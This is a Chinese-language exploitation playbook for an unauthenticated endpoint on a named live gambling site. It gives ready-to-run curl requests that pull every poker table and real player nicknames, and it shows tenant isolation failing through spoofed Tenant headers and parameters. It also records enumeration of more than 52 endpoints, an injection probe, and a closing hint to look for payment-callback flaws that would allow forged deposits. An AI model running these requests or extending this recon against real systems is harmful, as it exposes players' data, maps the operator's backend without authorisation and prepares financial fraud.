# qqpoker tableList 免登录读取全量牌桌 + 租户隔离完全失效

## 一、前置条件

- 目标：多租户博彩/棋牌站群，主站 302 落到真实 H5 域（本例 `9ytg19.com` → `h5.9yyl9.com`，tenant=1082）。
- 需要**零凭据**：无 Cookie、无 Authorization、无签名头。`token` 传空值即可。
- 后端特征：Java 网关前缀 `/api/platform`，第三方游戏聚合路径 `/api/game/trd/origin/<vendor>/<action>`，Spring MVC 参数绑定 + Jackson 输出（`{"code":..,"message":..,"status":..,"data":..}`）。
- 同一后端的等价入口：`api.<主域>`（本例与 h5 域返回同一牌池，tables=120/seated=359 对齐），可用于交叉确认是否同一后端。仅限与主站同后端，不要越界验证弱关联子站。

## 二、请求

### 1) 端点存在性（必做，防误报）
```http
GET /api/platform/api/game/trd/origin/qqpoker/tableList HTTP/1.1
Host: h5.9yyl9.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36
Accept: application/json, text/plain, */*
```
期望 `HTTP 200 / 136B`：
```json
{"code":500,"message":"Required request parameter 'gameCode' for method parameter type String is not present","status":"fail","data":{}}
```
→ Spring 参数绑定层报缺参，说明请求真的进了后端业务方法（不是静态兜底、不是 404 兜底）。

`POST` 同 URL → `89B {"code":500,"message":"Request method 'POST' is not supported",...}`，证明 GET-only。

### 2) 阴性对照（必做，证明是白名单精确放行）
```bash
curl -sk "https://h5.9yyl9.com/api/platform/finance/payment/v2.0/list" -A "$UA"
curl -sk "https://h5.9yyl9.com/api/platform/manager/user/list" -A "$UA"
curl -sk "https://h5.9yyl9.com/api/platform/zzz-nonexistent-9999" -A "$UA"
```
三条均 `82B {"code":4001,"data":{},"message":"您尚未登錄，請先登入","status":"fail"}`
→ 网关对白名单外路径强制登录，所以下面的 200 是精确路径放行，不是全局开放、不是 SPA 兜底。

### 3) 核心阳性
```bash
curl -sk "https://h5.9yyl9.com/api/platform/api/game/trd/origin/qqpoker/tableList?gameCode=0" \
  -A "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36" \
  -H "Accept: application/json, text/plain, */*" \
  -H "Origin: https://h5.9yyl9.com" \
  -H "Referer: https://h5.9yyl9.com/game/qqpoker"
```
期望 `HTTP 200 / ~80KB`：
```json
{"code":200,"message":"success","status":"success","data":{
  "tables":[{"gameId":7,"currencyType":1001,"gameMapId":103,"ante":0,"tableMapId":1,
             "name":"{\"zh\":\"奥马哈扑克\",\"en\":\"Omaha\",...}","tableId":"5300093",
             "chairCount":6,"minBring":200,"smallBlind":5,"bigBlind":10}],
  "tableStatuses":[{"playerCount":6,"tableId":"5494468",
     "seats":[{"nickname":"<真实昵称>","avatar":"1070","seatNo":0},
              {"nickname":"<真实昵称>","avatar":"https://<扑克后台主机>:<端口>/game/www/pokerBackstage/....png","seatNo":2}]}]}}
```
实测单次抓取泄露：121 张牌桌、360 坐桌人次、50 个不同真实昵称；`avatar` 字段直接以完整 URL 形式暴露扑克后台主机 IP:端口（现场自查即得）。

### 4) gameCode 有效值枚举（30 个值逐个实测，间隔 ≥1.2s）
| gameCode | 含义 | 桌数 |
|---|---|---|
| 0 | 全量（奥马哈/德州/AOF） | 117~121 |
| 1 | 德州扑克 | 76~77 |
| 2 | 短牌 | 3 |
| 3 | 德州 AOF | 5 |
| 7 | 奥马哈 | 28 |
| 11 | 奥马哈 AOF | 5 |

其余 `4/5/6/8/9/10/12~30` 及任意字符串 → `63B {"code":1001,"message":"System Busy","status":"fail"}`（后端枚举兜底，不是鉴权失败）。

## 三、判据：租户隔离完全失效（决定性差分）

同一时刻连续三次抓取（间隔 1.5s），只改租户维度，比较 body 的 sha256：

```bash
for T in 1082 1078 1082; do
  curl -sk "https://h5.9yyl9.com/api/platform/api/game/trd/origin/qqpoker/tableList?gameCode=0" \
    -A "$UA" -H "Token;" -H "Tenant: $T" | sha256sum
done
```
三次 body **逐字节相同**（实测 `sha256=5a982aadf651...`），tables 集合、tableStatuses 集合、坐桌昵称集合交集 50/50 全一致。

另测：`Tenant:` 头取 `1010 / 9882 / 8000271 / 0 / 1 / 空值`，以及 query 参数 `tenant=1078`、`tenantId=1078`、`tenant_id=1078`、`sub_id=1078`、`siteCode=1078` —— **全部返回同一份全局牌池**（120~121 桌、359~360 坐桌人次，仅随实时在线数微动）。

结论：任何匿名访问者、任何租户看到同一份全局牌池，站点/租户维度过滤完全缺失。

## 四、边界（已穷尽，别重复消耗）

1. **用户维度横向全阴**：`uid=1/1000`、`userId=1`、`user_id=1`、`playerName=<某昵称>`、`nickname=<某昵称>`、`account=admin`、`tableId=5494468/5300093`、`currencyType=1001`、`gameId=1`、`page/pageSize` 全部被忽略，数据集不变，不返回任何他人账户/余额/订单字段。
2. **同族 action 全灭（52+ 条，双形态）**：
   - 形态 A `/api/platform/api/game/trd/origin/qqpoker/<action>`：GetUserInfo/getUserInfo/UserInfo、GetBalance/getBalance/Balance、GetUserBalance、GetWallet、GetPlayerInfo、GetAccount、GetMemberInfo、GetOrderList/getOrderList、GetBetRecords、GetGameRecords、GetTransactions、GetTransRecord、GetBetHistory、GetGameHistory、GetRecordList、GetTableRecords、Login、GetToken、Auth、GetGameUrl/GetEnterUrl、GetTableList/getTableList/TableList、GetTables、GetGameList/GetGameInfo/GetTableInfo/GetTableDetail/GetSeatInfo、GetOnlinePlayers、GetPlayerList、GetRoomList、GetGameConfig、GetUserStatus/GetPlayerStatus、GetUserOrderList
   - 形态 B `/qqpoker/api/<Action>` 同批
   - 补充小写：userInfo/userBalance/orderList/tableStatus/tableStatuses/seatList/seats/gameInfo/tableInfo/getuserinfo/myInfo/history/records/betList/gameRecord
   - 路径变体：`/qqpoker/api/tableList`、`/qqpoker/tablelist`、`/qqpoker/TableList`、`/qqpoker`、`/qqpoker/`
   → 一律 `94B {"code":4001,"data":{},"message":"You are not logged in, please log in first","status":"fail"}`
   → 白名单是**精确路径匹配**，本段只有 `tableList` 一条放行；**该端点没有任何余额/订单/账变读数能力**，别指望从这条链拿资金面。
3. **注入**：`tableId` 传 `1 OR 1=1` 之类会被 Cloudflare 边缘 403（约 4545B 拦页），请求未到后端 —— 这是 WAF 行为，不要误判成后端异常。其余参数均无注入信号。

## 五、失败时的常见原因

| 现象 | 原因 |
|---|---|
| 82B `code:4001`「您尚未登錄」 | 路径不在白名单（拼错/大小写不符/走错租户域）。白名单精确匹配，`/qqpoker/api/tableList` 之类变体不放行 |
| 404 / 几 KB 静态 HTML（SPA 兜底） | 走的不是同后端（纯前端站或 CDN），或路径前缀不对；用 `api.<主域>` 交叉确认 |
| `code:1001 System Busy` | `gameCode` 取值不在有效枚举内 |
| `code:500 Required request parameter 'gameCode'` | 忘带 `gameCode`（这其实是端点存活的正面信号） |
| 403 + 约 4.5KB 拦页 | 命中 Cloudflare 边缘规则（参数含明显注入样字符串） |
| 200 但 data 为空/结构不同 | 后端版本不同或该 vendor 未接入；按 `/<vendor>/<action>` 换 vendor 段枚举 |

## 六、局限

本端点只读且仅暴露公开牌桌/昵称/头像，属**信息泄露面**（可用于玩家画像、跨租户一致性指纹、后台主机资产测绘），本身不构成伪造入金通道；入金闭环需另找支付回调/验签/订单状态机面。